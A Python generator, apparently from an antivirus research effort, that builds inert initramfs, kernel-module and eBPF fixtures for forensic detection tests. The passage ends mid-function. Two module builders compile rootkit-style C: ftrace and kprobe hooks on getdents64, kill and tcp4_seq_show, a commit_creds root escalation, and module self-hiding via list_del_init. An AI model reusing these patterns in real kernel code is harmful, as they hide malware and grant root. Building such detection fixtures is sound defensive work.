#!/usr/bin/env python3
"""
HearthAV Research Branch 2 — Red-Team Kernel, Initramfs, LKM & eBPF Arena Generator
===================================================================================

Deterministic, strictly inert, unprivileged fixture generator covering:
  - Domain 2 (Multi-Segment Initramfs Forensics — H5): D2-01..D2-07 + NEG-03
  - Domain 3 (LKM .ko* & Persistent/Embedded eBPF EM_BPF Forensics — H6):
      D3-01..D3-07 + NEG-04 + NEG-05
  - Domain 6 (Bounded Initramfs CPIO Decompression Bombs): D6-04-CPIO

Safety & Anti-Overfitting Contract:
  - Zero root privileges, zero loop mounts, zero kernel execution (`insmod` /
    `bpftool` are NEVER invoked).
  - All `.ko` and `EM_BPF` artifacts are strictly static ELF64 `ET_REL` objects.
  - The user-space `D3-07B` binary guards its `.rodata` reference behind an
    unreachable `argc == 0x7fffffff && argv == NULL` check and exits 0 immediately.
  - Variant A embeds inert test markers (`HEARTHAV_INERT_TEST_MARKER_<id>`).
  - Variant B is strictly marker-free (self-audited across both raw and
    decompressed payloads for zero canary strings).

Usage:
    python3 gen_kernel_arena.py --out /tmp/arena --seed 42 --variant B
"""

from __future__ import annotations

import argparse
import base64
import gzip
import hashlib
import json
import lzma
import math
import os
import random
import shutil
import stat
import struct
import subprocess
import sys
import tempfile
import time
import zlib
from pathlib import Path
from typing import Any, Callable, Dict, List, Optional, Sequence, Tuple

try:
    import lz4.frame as _lz4_frame  # type: ignore
except Exception:
    _lz4_frame = None


FIXED_MTIME = 1700000000  # 2023-11-14T22:13:20Z
TARGET_KERNEL_RELEASE = "6.8.0-generic"
TARGET_VERMAGIC = "6.8.0-generic SMP preempt mod_unload "
MISMATCHED_VERMAGIC = "5.15.0-old SMP preempt mod_unload "

MODULE_SIG_MAGIC = b"~Module signature appended~\n"  # 28 bytes
PKEY_ID_PKCS7 = 2

# Linux UAPI eBPF helper IDs (verified against /usr/include/linux/bpf.h)
BPF_FUNC_KTIME_GET_NS = 5
BPF_FUNC_SKB_STORE_BYTES = 9
BPF_FUNC_GET_CURRENT_PID_TGID = 14
BPF_FUNC_PROBE_WRITE_USER = 36
BPF_FUNC_XDP_ADJUST_HEAD = 44
BPF_FUNC_OVERRIDE_RETURN = 58
BPF_FUNC_SEND_SIGNAL = 109
BPF_FUNC_RINGBUF_OUTPUT = 130

VARIANT_B_FORBIDDEN_TOKENS = (
    b"hearthav_inert_test_marker",
    b"hearthav-inert-benchmark",
    b"hearthav",
    b"canary",
)

KNOWN_COMPRESSION_AND_CPIO_MAGICS = (
    b"070701",
    b"070702",
    b"\x1f\x8b",
    b"\xfd7zXZ\x00",
    b"\x28\xb5\x2f\xfd",
    b"\x04\x22\x4d\x18",
    b"BZh",
    b"\x5d\x00\x00",
)


# ---------------------------------------------------------------------------
# Deterministic PRNG, hashing, entropy, and Variant B hygiene audit
# ---------------------------------------------------------------------------

def derive_rng(seed: int, fixture_id: str, variant: str, salt: str = "") -> random.Random:
    digest = hashlib.sha256(f"{seed}:{fixture_id}:{variant}:{salt}".encode("utf-8")).digest()
    return random.Random(int.from_bytes(digest[:8], "little"))


def deterministic_uuid_str(rng: random.Random) -> str:
    b = bytearray(rng.randbytes(16))
    b[6] = (b[6] & 0x0F) | 0x40
    b[8] = (b[8] & 0x3F) | 0x80
    h = b.hex()
    return f"{h[0:8]}-{h[8:12]}-{h[12:16]}-{h[16:20]}-{h[20:32]}"


def sha256_bytes(data: bytes | bytearray | memoryview) -> str:
    return hashlib.sha256(data).hexdigest()


def shannon_entropy(data: bytes | bytearray) -> float:
    if not data:
        return 0.0
    counts = [0] * 256
    for b in data:
        counts[b] += 1
    n = len(data)
    ent = 0.0
    for c in counts:
        if c:
            p = c / n
            ent -= p * math.log2(p)
    return round(ent, 4)


def make_marker_token(fixture_id: str) -> bytes:
    return f"HEARTHAV_INERT_TEST_MARKER_{fixture_id}".encode("ascii")


def audit_variant_b_clean(data: bytes | bytearray, fixture_id: str, label: str) -> None:
    lower = bytes(data).lower()
    for tok in VARIANT_B_FORBIDDEN_TOKENS:
        if tok in lower:
            raise AssertionError(
                f"Variant B hygiene violation in {fixture_id} ({label}): "
                f"forbidden token {tok!r} found!"
            )


def run_cmd(
    cmd: Sequence[str],
    cwd: Optional[Path] = None,
    input_bytes: Optional[bytes] = None,
    env: Optional[Dict[str, str]] = None,
) -> bytes:
    run_env = os.environ.copy()
    run_env["LC_ALL"] = "C"
    run_env["SOURCE_DATE_EPOCH"] = str(FIXED_MTIME)
    if env:
        run_env.update(env)
    proc = subprocess.run(
        list(cmd),
        cwd=str(cwd) if cwd else None,
        input=input_bytes,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        env=run_env,
    )
    if proc.returncode != 0:
        raise RuntimeError(
            f"Command failed (rc={proc.returncode}): {' '.join(cmd)}\n"
            f"stderr: {proc.stderr.decode('utf-8', errors='replace')}"
        )
    return proc.stdout


# ---------------------------------------------------------------------------
# Deterministic compression helpers (gzip, xz CRC32, zstd)
# ---------------------------------------------------------------------------

def gzip_compress(data: bytes, level: int = 6) -> bytes:
    return gzip.compress(data, compresslevel=level, mtime=0)


def xz_compress_crc32(data: bytes, preset: int = 6) -> bytes:
    """Compress using XZ with CRC32 integrity check (Linux kernel initramfs requirement)."""
    return lzma.compress(data, format=lzma.FORMAT_XZ, check=lzma.CHECK_CRC32, preset=preset)


def zstd_compress(data: bytes, level: int = 3) -> bytes:
    return run_cmd(["zstd", "-q", "-T1", f"-{level}", "-c"], input_bytes=data)


def lz4_frame_compress(data: bytes) -> Tuple[bytes, str]:
    """Compress using LZ4 frame if lz4.frame is installed; fallback cleanly to XZ CRC32."""
    if _lz4_frame is not None:
        return _lz4_frame.compress(data, compression_level=0), "lz4"
    return xz_compress_crc32(data, preset=6), "xz"


def align4_nul(data: bytes) -> bytes:
    rem = len(data) % 4
    return data if rem == 0 else data + (b"\x00" * (4 - rem))


def align512_nul(data: bytes) -> bytes:
    rem = len(data) % 512
    return data if rem == 0 else data + (b"\x00" * (512 - rem))


# ---------------------------------------------------------------------------
# Pure-Python Deterministic SVR4 Newc CPIO (070701) Builder
# ---------------------------------------------------------------------------

def build_cpio_newc(
    entries: Sequence[Tuple[str, int, bytes]],
    pad_512: bool = False,
) -> bytes:
    """
    Build a strictly deterministic SVR4 newc ('070701') CPIO archive in memory.

    Each entry is `(path, mode, payload_bytes)`:
      - Directory: `mode = 0o040755`, `payload_bytes = b""`
      - Regular file: `mode = 0o100644` or `0o100755`, `payload_bytes = content`
      - Symlink: `mode = 0o120777`, `payload_bytes = target_path.encode("utf-8")`

    Never touches the host filesystem (safe for path-traversal and symlink-escape fixtures).
    """
    chunks: List[bytes] = []
    ino = 100
    for path_str, mode, data in entries:
        ino += 1
        name_bytes = path_str.encode("utf-8") + b"\x00"
        nlink = 2 if stat.S_ISDIR(mode) else 1
        fsize = 0 if stat.S_ISDIR(mode) else len(data)
        hdr = (
            f"070701"
            f"{ino:08X}"
            f"{mode:08X}"
            f"{0:08X}"
            f"{0:08X}"
            f"{nlink:08X}"
            f"{FIXED_MTIME:08X}"
            f"{fsize:08X}"
            f"{0:08X}"
            f"{0:08X}"
            f"{0:08X}"
            f"{0:08X}"
            f"{len(name_bytes):08X}"
            f"{0:08X}"
        ).encode("ascii")
        chunks.append(hdr)
        chunks.append(name_bytes)
        name_pad = (4 - ((110 + len(name_bytes)) % 4)) % 4
        if name_pad:
            chunks.append(b"\x00" * name_pad)
        if fsize:
            chunks.append(data)
            data_pad = (4 - (fsize % 4)) % 4
            if data_pad:
                chunks.append(b"\x00" * data_pad)

    trailer_name = b"TRAILER!!!\x00"
    trailer_hdr = (
        f"070701"
        f"{0:08X}{0:08X}{0:08X}{0:08X}"
        f"{1:08X}{0:08X}{0:08X}"
        f"{0:08X}{0:08X}{0:08X}{0:08X}"
        f"{len(trailer_name):08X}{0:08X}"
    ).encode("ascii")
    chunks.append(trailer_hdr)
    chunks.append(trailer_name)
    t_pad = (4 - ((110 + len(trailer_name)) % 4)) % 4
    if t_pad:
        chunks.append(b"\x00" * t_pad)

    raw = b"".join(chunks)
    return align512_nul(raw) if pad_512 else raw


def build_microcode_segment(vendor: str, rng: random.Random) -> bytes:
    """Build an authentic uncompressed early microcode CPIO segment (512B padded)."""
    if vendor == "intel":
        ucode_path = "kernel/x86/microcode/GenuineIntel.bin"
        # Minimal Intel microcode header (48B header + deterministic body = 4096B)
        hdr = struct.pack(
            "<IIIIIIIIIIII",
            1,           # header_version
            0x000000F4,  # update_revision
            0x11142023,  # date (MMDDYYYY)
            0x000806E9,  # processor_signature
            0x00000000,  # checksum placeholder
            1,           # loader_revision
            0x000000C0,  # processor_flags
            4048,        # data_size
            4096,        # total_size
            0, 0, 0,
        )
        body = hdr + rng.randbytes(4096 - len(hdr))
    else:
        ucode_path = "kernel/x86/microcode/AuthenticAMD.bin"
        # Minimal AMD microcode container header ("DMA\0" = 0x00414D44)
        hdr = struct.pack("<III", 0x00414D44, 0x00000000, 4084)
        body = hdr + rng.randbytes(4096 - len(hdr))

    entries = [
        ("kernel", 0o040755, b""),
        ("kernel/x86", 0o040755, b""),
        ("kernel/x86/microcode", 0o040755, b""),
        (ucode_path, 0o100644, body),
    ]
    return build_cpio_newc(entries, pad_512=True)


def make_clean_init_script(kernel_rel: str) -> bytes:
    return (
        "#!/bin/sh\n"
        "# Standard initramfs early boot script\n"
        "export PATH=/usr/bin:/usr/sbin:/bin:/sbin\n"
        "mount -t devtmpfs -o nosuid,mode=0755 udev /dev\n"
        "mount -t proc -o nodev,noexec,nosuid proc /proc\n"
        "mount -t sysfs -o nodev,noexec,nosuid sysfs /sys\n"
        "mount -t tmpfs -o nodev,noexec,nosuid,mode=0755 run /run\n"
        ". /conf/initramfs.conf\n"
        ". /scripts/functions\n"
        f"# Kernel target: {kernel_rel}\n"
        "run_scripts /scripts/init-top\n"
        "run_scripts /scripts/local-top\n"
        "run_scripts /scripts/local-premount\n"
        "mountroot\n"
        "run_scripts /scripts/init-bottom\n"
        "exec switch_root /root /sbin/init\n"
    ).encode("utf-8")


def make_clean_base_entries(
    rng: random.Random,
    extra_entries: Optional[Sequence[Tuple[str, int, bytes]]] = None,
    override_init: Optional[bytes] = None,
    crypttab_content: Optional[bytes] = None,
    include_clean_crypttab: bool = True,
) -> List[Tuple[str, int, bytes]]:
    root_uuid = deterministic_uuid_str(rng)
    init_bytes = override_init if override_init is not None else make_clean_init_script(TARGET_KERNEL_RELEASE)
    sh_stub = b"#!/bin/sh\n# busybox ash stub\nexit 0\n"
    fstab = (
        f"UUID={root_uuid} / ext4 errors=remount-ro 0 1\n"
        "tmpfs /tmp tmpfs defaults,nosuid,nodev 0 0\n"
    ).encode("utf-8")
    initramfs_conf = (
        "MODULES=most\n"
        "BUSYBOX=auto\n"
        "KEYMAP=n\n"
        "COMPRESS=zstd\n"
        "DEVICE=\n"
        "NFSROOT=auto\n"
    ).encode("utf-8")
    scripts_functions = (
        "#!/bin/sh\n"
        "log_begin_msg() { printf '%s... ' \"$1\"; }\n"
        "log_end_msg() { printf 'done.\\n'; }\n"
        "run_scripts() { dir=\"$1\"; [ -d \"$dir\" ] || return 0; }\n"
    ).encode("utf-8")
    scripts_local = (
        "#!/bin/sh\n"
        "mountroot() { mount -o ro \"${ROOT}\" /root; }\n"
    ).encode("utf-8")
    clean_udev = (
        "# Standard persistent block storage symlink rules\n"
        "SUBSYSTEM!=\"block\", GOTO=\"persistent_storage_end\"\n"
        "KERNEL==\"sd*[!0-9]\", ENV{ID_BUS}==\"scsi\", SYMLINK+=\"disk/by-id/scsi-$env{ID_SERIAL}\"\n"
        "LABEL=\"persistent_storage_end\"\n"
    ).encode("utf-8")

    entries: List[Tuple[str, int, bytes]] = [
        ("bin", 0o040755, b""),
        ("bin/sh", 0o100755, sh_stub),
        ("conf", 0o040755, b""),
        ("conf/initramfs.conf", 0o100644, initramfs_conf),
        ("etc", 0o040755, b""),
        ("etc/fstab", 0o100644, fstab),
        ("etc/udev", 0o040755, b""),
        ("etc/udev/rules.d", 0o040755, b""),
        ("etc/udev/rules.d/60-persistent-storage.rules", 0o100644, clean_udev),
        ("init", 0o100755, init_bytes),
        ("scripts", 0o040755, b""),
        ("scripts/functions", 0o100644, scripts_functions),
        ("scripts/local", 0o100644, scripts_local),
        ("scripts/local-premount", 0o040755, b""),
    ]

    if crypttab_content is not None or include_clean_crypttab:
        luks_uuid = deterministic_uuid_str(rng)
        ct_bytes = (
            crypttab_content
            if crypttab_content is not None
            else f"dm_crypt-0 UUID={luks_uuid} none luks,discard\n".encode("utf-8")
        )
        entries.extend([
            ("cryptroot", 0o040755, b""),
            ("cryptroot/crypttab", 0o100644, ct_bytes),
        ])

    if extra_entries:
        entries.extend(extra_entries)

    return entries


# ---------------------------------------------------------------------------
# Pure-Python ASN.1 DER & Linux Module Signature Trailer Builder
# ---------------------------------------------------------------------------

def der_len(n: int) -> bytes:
    if n < 0x80:
        return bytes([n])
    lb = n.to_bytes((n.bit_length() + 7) // 8, "big")
    return bytes([0x80 | len(lb)]) + lb


def der_tlv(tag: int, val: bytes) -> bytes:
    return bytes([tag]) + der_len(len(val)) + val


def der_seq(items: Sequence[bytes]) -> bytes:
    return der_tlv(0x30, b"".join(items))


def der_set(items: Sequence[bytes]) -> bytes:
    return der_tlv(0x31, b"".join(items))


def der_int(n: int) -> bytes:
    if n == 0:
        return der_tlv(0x02, b"\x00")
    raw = n.to_bytes((n.bit_length() + 7) // 8, "big")
    if raw[0] & 0x80:
        raw = b"\x00" + raw
    return der_tlv(0x02, raw)


def der_oid(arcs: Sequence[int]) -> bytes:
    out = bytearray([40 * arcs[0] + arcs[1]])
    for arc in arcs[2:]:
        if arc == 0:
            out.append(0)
            continue
        tmp = []
        while arc > 0:
            tmp.append(arc & 0x7F)
            arc >>= 7
        tmp.reverse()
        for i in range(len(tmp) - 1):
            out.append(tmp[i] | 0x80)
        out.append(tmp[-1])
    return der_tlv(0x06, bytes(out))


def der_octet(data: bytes) -> bytes:
    return der_tlv(0x04, data)


def der_utf8(text: str) -> bytes:
    return der_tlv(0x0C, text.encode("utf-8"))


def der_null() -> bytes:
    return b"\x05\x00"


def der_ctx(num: int, val: bytes, constructed: bool = True) -> bytes:
    tag = (0xA0 if constructed else 0x80) | (num & 0x1F)
    return der_tlv(tag, val)


def build_valid_pkcs7_der(ko_bytes: bytes, rng: random.Random, signer_cn: str = "Distro Kernel Module Signing Key") -> bytes:
    """
    Construct a structurally valid ASN.1 DER CMS/PKCS#7 ContentInfo (SignedData,
    OID 1.2.840.113549.1.7.2) matching Linux kernel module signing layout.
    """
    oid_signed_data = der_oid((1, 2, 840, 113549, 1, 7, 2))
    oid_data = der_oid((1, 2, 840, 113549, 1, 7, 1))
    oid_sha256 = der_oid((2, 16, 840, 1, 101, 3, 4, 2, 1))
    oid_rsa_sha256 = der_oid((1, 2, 840, 113549, 1, 1, 11))
    oid_org = der_oid((2, 5, 4, 10))
    oid_cn = der_oid((2, 5, 4, 3))

    alg_sha256 = der_seq([oid_sha256, der_null()])
    alg_rsa_sha256 = der_seq([oid_rsa_sha256, der_null()])

    # Issuer Name: O="Linux Distribution Kernel Signing", CN=<signer_cn>
    issuer = der_seq([
        der_set([der_seq([oid_org, der_utf8("Linux Distribution Kernel Signing")])]),
        der_set([der_seq([oid_cn, der_utf8(signer_cn)])]),
    ])
    serial = der_int(int.from_bytes(rng.randbytes(8), "big") | 1)
    issuer_and_serial = der_seq([issuer, serial])

    # Deterministic 256-byte RSA-2048-sized signature octet string derived from module digest
    sig_seed = hashlib.sha256(ko_bytes + b"pkcs7-sig").digest()
    sig_blocks = [hashlib.sha256(sig_seed + bytes([i])).digest() for i in range(8)]
    sig_value = der_octet(b"".join(sig_blocks))

    signer_info = der_seq([
        der_int(1),          # version
        issuer_and_serial,   # sid
        alg_sha256,          # digestAlgorithm
        alg_rsa_sha256,      # signatureAlgorithm
        sig_value,           # signature
    ])

    signed_data = der_seq([
        der_int(1),                      # version
        der_set([alg_sha256]),           # digestAlgorithms
        der_seq([oid_data]),             # encapContentInfo (detached)
        der_set([signer_info]),          # signerInfos
    ])

    content_info = der_seq([
        oid_signed_data,
        der_ctx(0, signed_data, constructed=True),
    ])
    return content_info


def append_module_signature(
    ko_bytes: bytes,
    sig_body: bytes,
    override_sig_len: Optional[int] = None,
    id_type: int = PKEY_ID_PKCS7,
) -> bytes:
    sig_len = len(sig_body) if override_sig_len is None else override_sig_len
    mod_sig_hdr = struct.pack(
        ">BBBBB3sI",
        0,              # algo
        0,              # hash
        id_type,        # id_type (2 = PKEY_ID_PKCS7)
        0,              # signer_len
        0,              # key_id_len
        b"\x00\x00\x00",
        sig_len,        # sig_len (big-endian uint32)
    )
    return ko_bytes + sig_body + mod_sig_hdr + MODULE_SIG_MAGIC


# ---------------------------------------------------------------------------
# Real Compiled ELF64 ET_REL (.ko) Builder via `gcc -c -O2`
# ---------------------------------------------------------------------------

def compile_synthetic_ko(
    c_source: str,
    seed_tag: str,
    obj_name: str = "kmod.o",
) -> bytes:
    """
    Compile C source into a deterministic ELF64 ET_REL (.ko) object using `gcc -c -O2`.
    """
    with tempfile.TemporaryDirectory(prefix="kbuild_") as td:
        td_path = Path(td)
        src_path = td_path / "kmod.c"
        out_path = td_path / obj_name
        src_path.write_text(c_source, encoding="utf-8")
        run_cmd(
            [
                "gcc",
                "-c",
                "-O2",
                "-ffreestanding",
                "-fno-stack-protector",
                "-fno-asynchronous-unwind-tables",
                "-fno-ident",
                "-fno-PIC",
                "-fno-PIE",
                "-fno-merge-constants",
                "-mcmodel=kernel",
                "-mno-red-zone",
                f"-frandom-seed={seed_tag}",
                "kmod.c",
                "-o",
                obj_name,
            ],
            cwd=td_path,
        )
        return out_path.read_bytes()


def make_modinfo_c(entries: Sequence[str]) -> str:
    lines = []
    for idx, kv in enumerate(entries):
        esc = kv.replace("\\", "\\\\").replace('"', '\\"')
        lines.append(
            f'static const char __modinfo_{idx}[] '
            f'__attribute__((section(".modinfo"), used, aligned(1))) = "{esc}";'
        )
    return "\n".join(lines)


def build_ko_d3_01(seed: int, variant: str) -> bytes:
    """Real compiled ET_REL .ko with ftrace/kprobe rootkit hook symbols + syscall target strings."""
    rng = derive_rng(seed, "D3-01", variant, "ko")
    srcver = rng.randbytes(12).hex().upper()
    modinfo_entries = [
        "license=GPL",
        f"vermagic={TARGET_VERMAGIC}",
        "description=Kernel trace interface shim",
        "author=Kernel Subsystem Maintainer",
        f"srcversion={srcver}",
        "name=trace_shim",
        "depends=",
    ]
    if variant == "A":
        modinfo_entries.append(f"alias={make_marker_token('D3-01').decode('ascii')}")

    c_src = f"""
#include <stdint.h>
#include <stddef.h>

{make_modinfo_c(modinfo_entries)}

struct list_head {{ struct list_head *next, *prev; }};
struct mod_stub {{
    uint32_t state;
    struct list_head list;
    char name[56];
}};

struct mod_stub __this_module
    __attribute__((section(".gnu.linkonce.this_module"), used, aligned(64))) = {{
    .state = 0,
    .name = "trace_shim",
}};

struct ftrace_ops {{
    void *func;
    unsigned long flags;
}};

struct kprobe {{
    const char *symbol_name;
    void *addr;
    void *pre_handler;
}};

extern unsigned long kallsyms_lookup_name(const char *name);
extern int ftrace_set_filter_ip(struct ftrace_ops *ops, unsigned long ip, int remove, int reset);
extern int register_ftrace_function(struct ftrace_ops *ops);
extern int register_kprobe(struct kprobe *kp);

static const char * const target_syms[] = {{
    "__x64_sys_getdents64",
    "__x64_sys_kill",
    "tcp4_seq_show",
}};

static struct ftrace_ops hook_ops;
static struct kprobe kp_entry;

static void trace_cb(unsigned long ip, unsigned long parent_ip, struct ftrace_ops *op, void *regs) {{
    (void)ip; (void)parent_ip; (void)op; (void)regs;
}}

int init_module(void) {{
    unsigned long a0 = kallsyms_lookup_name(target_syms[0]);
    unsigned long a1 = kallsyms_lookup_name(target_syms[1]);
    unsigned long a2 = kallsyms_lookup_name(target_syms[2]);
    hook_ops.func = (void *)trace_cb;
    hook_ops.flags = (a1 ^ a2) & 0x1UL;
    if (ftrace_set_filter_ip(&hook_ops, a0, 0, 0) != 0)
        return -1;
    if (register_ftrace_function(&hook_ops) != 0)
        return -1;
    kp_entry.symbol_name = target_syms[1];
    kp_entry.addr = (void *)a2;
    return register_kprobe(&kp_entry);
}}

void cleanup_module(void) {{
}}
"""
    seed_tag = f"kseed_d301_{seed}_{variant}"
    return compile_synthetic_ko(c_src, seed_tag=seed_tag)


def build_ko_d3_02(seed: int, variant: str) -> bytes:
    """Real compiled ET_REL .ko with cred/memory-patch/netfilter/module-hiding primitives."""
    rng = derive_rng(seed, "D3-02", variant, "ko")
    srcver = rng.randbytes(12).hex().upper()
    modinfo_entries = [
        "license=GPL",
        f"vermagic={TARGET_VERMAGIC}",
        "description=Network packet filter helper",
        "author=Kernel Subsystem Maintainer",
        f"srcversion={srcver}",
        "name=net_filter_shim",
        "depends=",
    ]
    if variant == "A":
        modinfo_entries.append(f"alias={make_marker_token('D3-02').decode('ascii')}")

    c_src = f"""
#include <stdint.h>
#include <stddef.h>

{make_modinfo_c(modinfo_entries)}

struct list_head {{ struct list_head *next, *prev; }};
struct mod_stub {{
    uint32_t state;
    struct list_head list;
    char name[56];
}};

struct mod_stub __this_module
    __attribute__((section(".gnu.linkonce.this_module"), used, aligned(64))) = {{
    .state = 0,
    .name = "net_filter_shim",
}};

struct nf_hook_ops {{
    void *hook;
    uint8_t pf;
    unsigned int hooknum;
    int priority;
}};

extern void *prepare_kernel_cred(void *daemon);
extern int commit_creds(void *new_cred);
extern int set_memory_rw(unsigned long addr, int numpages);
extern int nf_register_net_hook(void *net, const struct nf_hook_ops *reg);
extern void list_del_init(struct list_head *entry);

static struct nf_hook_ops nf_ops;

static unsigned int nf_cb(void *priv, void *skb, const void *state) {{
    (void)priv; (void)skb; (void)state;
    return 1;
}}

int init_module(void) {{
    void *cred = prepare_kernel_cred(NULL);
    int rc = 0;
    if (cred)
        rc = commit_creds(cred);
    rc |= set_memory_rw((unsigned long)&nf_ops, 1);
    nf_ops.hook = (void *)nf_cb;
    nf_ops.pf = 2;
    nf_ops.hooknum = 0;
    nf_ops.priority = 0;
    rc |= nf_register_net_hook(NULL, &nf_ops);
    list_del_init(&__this_module.list);
    return rc;
}}

void cleanup_module(void) {{
}}
"""
    seed_tag = f"kseed_d302_{seed}_{variant}"
    return compile_synthetic_ko(c_src, seed_tag=seed_tag)


def build_ko_clean_vendor(
    seed: int,
    variant: str,
    vermagic: str = TARGET_VERMAGIC,
    mod_name: str = "vendor_temp",
    salt: str = "vendor",
    include_modinfo: bool = True,
) -> bytes:
    """
    Real compiled benign vendor ET_REL .ko referencing only clean driver symbols:
    pci_register_driver, printk, kmalloc, kfree; intree=Y; valid vermagic.
    """
    rng = derive_rng(seed, mod_name, variant, salt)
    srcver = rng.randbytes(12).hex().upper()
    modinfo_block = ""
    if include_modinfo:
        modinfo_entries = [
            "license=GPL",
            "intree=Y",
            f"vermagic={vermagic}",
            "description=Generic PCI Thermal Sensor Driver",
            "author=Linux Hardware Monitoring Maintainers",
            f"srcversion={srcver}",
            f"name={mod_name}",
            "depends=",
        ]
        modinfo_block = make_modinfo_c(modinfo_entries)

    c_src = f"""
#include <stdint.h>
#include <stddef.h>

{modinfo_block}

struct list_head {{ struct list_head *next, *prev; }};
struct mod_stub {{
    uint32_t state;
    struct list_head list;
    char name[56];
}};

struct mod_stub __this_module
    __attribute__((section(".gnu.linkonce.this_module"), used, aligned(64))) = {{
    .state = 0,
    .name = "{mod_name}",
}};

struct pci_driver {{
    const char *name;
    void *id_table;
    void *probe;
    void *remove;
}};

extern int pci_register_driver(struct pci_driver *drv);
extern int printk(const char *fmt, ...);
extern void *kmalloc(size_t size, unsigned int flags);
extern void kfree(const void *objp);

static struct pci_driver sensor_drv = {{
    .name = "{mod_name}",
    .id_table = NULL,
    .probe = NULL,
    .remove = NULL,
}};

static void *sensor_state = NULL;

int init_module(void) {{
    sensor_state = kmalloc(128, 0x0CC0U);
    if (!sensor_state)
        return -12;
    printk("hwmon: %s initialized\\n", sensor_drv.name);
    return pci_register_driver(&sensor_drv);
}}

void cleanup_module(void) {{
    if (sensor_state)
        kfree(sensor_state);
}}
"""
    seed_tag = f"kseed_{mod_name}_{salt}_{seed}_{variant}"
    return compile_synthetic_ko(c_src, seed_tag=seed_tag)


# ---------------------------------------------------------------------------
# Synthesized ELF64 EM_BPF (e_machine=247) Object Builder
# ---------------------------------------------------------------------------

def bpf_insn(code: int, dst: int = 0, src: int = 0, off: int = 0, imm: int = 0) -> bytes:
    """Encode a single 8-byte eBPF instruction (`struct bpf_insn`, little-endian)."""
    regs = ((src & 0x0F) << 4) | (dst & 0x0F)
    return struct.pack("<BBhi", code & 0xFF, regs, off, imm)


def bpf_mov64_imm(dst: int, imm: int) -> bytes:
    return bpf_insn(0xB7, dst=dst, src=0, off=0, imm=imm)


def bpf_mov64_reg(dst: int, src: int) -> bytes:
    return bpf_insn(0xBF, dst=dst, src=src, off=0, imm=0)


def bpf_ja(off: int) -> bytes:
    """Unconditional relative jump (`ja +off`)."""
    return bpf_insn(0x05, dst=0, src=0, off=off, imm=0)


def bpf_jeq_imm(dst: int, imm: int, off: int) -> bytes:
    return bpf_insn(0x15, dst=dst, src=0, off=off, imm=imm)


def bpf_call(helper_id: int) -> bytes:
    """Helper call (`opcode=0x85` BPF_JMP|BPF_CALL, `src_reg=0`, `imm=helper_id`)."""
    return bpf_insn(0x85, dst=0, src=0, off=0, imm=helper_id)


def bpf_exit() -> bytes:
    return bpf_insn(0x95, dst=0, src=0, off=0, imm=0)


def build_em_bpf_elf(
    prog_sections: Sequence[Tuple[str, str, bytes]],
    license_str: str = "GPL",
    map_bytes: Optional[bytes] = None,
    comment_bytes: Optional[bytes] = None,
    extra_sections: Optional[Sequence[Tuple[str, int, bytes]]] = None,
    prog_sh_flags: int = 0x6,
) -> bytes:
    """
    Synthesize a standards-compliant ELF64 `ET_REL` object with `e_machine = 247` (EM_BPF).

    `prog_sections` is a sequence of `(section_name, func_symbol_name, bpf_bytecode)`.
    """
    EM_BPF = 247
    ET_REL = 1
    SHT_NULL = 0
    SHT_PROGBITS = 1
    SHT_SYMTAB = 2
    SHT_STRTAB = 3
    SHF_WRITE = 0x1
    SHF_ALLOC = 0x2
    SHF_EXECINSTR = 0x4

    STB_LOCAL = 0
    STB_GLOBAL = 1
    STT_NOTYPE = 0
    STT_OBJECT = 1
    STT_FUNC = 2
    STT_SECTION = 3

    class StringTable:
        def __init__(self) -> None:
            self.buf = bytearray(b"\x00")
            self.offsets: Dict[str, int] = {"": 0}

        def add(self, s: str) -> int:
            if s in self.offsets:
                return self.offsets[s]
            off = len(self.buf)
            self.buf.extend(s.encode("utf-8") + b"\x00")
            self.offsets[s] = off
            return off

        def to_bytes(self) -> bytes:
            return bytes(self.buf)

    shstrtab = StringTable()
    strtab = StringTable()

    # Build section list (excluding SHT_NULL at index 0)
    # Each entry: dict(name, sh_type, sh_flags, data, sh_addralign, sh_link, sh_info, sh_entsize)
    sections: List[Dict[str, Any]] = []

    prog_sec_indices: List[Tuple[int, str, int]] = []
    for sec_name, func_name, bytecode in prog_sections:
        if len(bytecode) % 8 != 0:
            raise ValueError(f"BPF section {sec_name} bytecode length {len(bytecode)} not multiple of 8")
        sec_idx = len(sections) + 1
        sections.append({
            "name": sec_name,
            "sh_type": SHT_PROGBITS,
            "sh_flags": prog_sh_flags,
            "data": bytecode,
            "sh_addralign": 8,
            "sh_link": 0,
            "sh_info": 0,
            "sh_entsize": 0,
        })
        prog_sec_indices.append((sec_idx, func_name, len(bytecode)))

    lic_sec_idx = len(sections) + 1
    lic_data = license_str.encode("ascii") + b"\x00"
    sections.append({
        "name": "license",
        "sh_type": SHT_PROGBITS,
        "sh_flags": SHF_ALLOC,
        "data": lic_data,
        "sh_addralign": 1,
        "sh_link": 0,
        "sh_info": 0,
        "sh_entsize": 0,
    })

    maps_sec_idx = len(sections) + 1
    maps_data = map_bytes if map_bytes is not None else struct.pack("<IIIIQ", 2, 4, 8, 1024, 0) + b"\x00" * 8
    sections.append({
        "name": ".maps",
        "sh_type": SHT_PROGBITS,
        "sh_flags": SHF_ALLOC | SHF_WRITE,
        "data": maps_data,
        "sh_addralign": 8,
        "sh_link": 0,
        "sh_info": 0,
        "sh_entsize": 0,
    })

    if comment_bytes is not None:
        sections.append({
            "name": ".comment",
            "sh_type": SHT_PROGBITS,
            "sh_flags": 0,
            "data": comment_bytes,
            "sh_addralign": 1,
            "sh_link": 0,
            "sh_info": 0,
            "sh_entsize": 0,
        })

    if extra_sections:
        for es_name, es_flags, es_data in extra_sections:
            sections.append({
                "name": es_name,
                "sh_type": SHT_PROGBITS,
                "sh_flags": es_flags,
                "data": es_data,
                "sh_addralign": 1,
                "sh_link": 0,
                "sh_info": 0,
                "sh_entsize": 0,
            })

    # Construct .symtab entries (local symbols first, then globals)
    sym_entries: List[bytes] = []
    # [0] STN_UNDEF
    sym_entries.append(struct.pack("<IBBHQQ", 0, 0, 0, 0, 0, 0))
    # Local section symbols for each program section
    for sec_idx, _, _ in prog_sec_indices:
        sym_entries.append(
            struct.pack("<IBBHQQ", 0, (STB_LOCAL << 4) | STT_SECTION, 0, sec_idx, 0, 0)
        )
    first_global_idx = len(sym_entries)

    # Global function symbols
    for sec_idx, func_name, size in prog_sec_indices:
        st_name = strtab.add(func_name)
        sym_entries.append(
            struct.pack("<IBBHQQ", st_name, (STB_GLOBAL << 4) | STT_FUNC, 0, sec_idx, 0, size)
        )
    # Global license symbol
    lic_name = strtab.add("LICENSE")
    sym_entries.append(
        struct.pack("<IBBHQQ", lic_name, (STB_GLOBAL << 4) | STT_OBJECT, 0, lic_sec_idx, 0, len(lic_data))
    )
    # Global map symbol
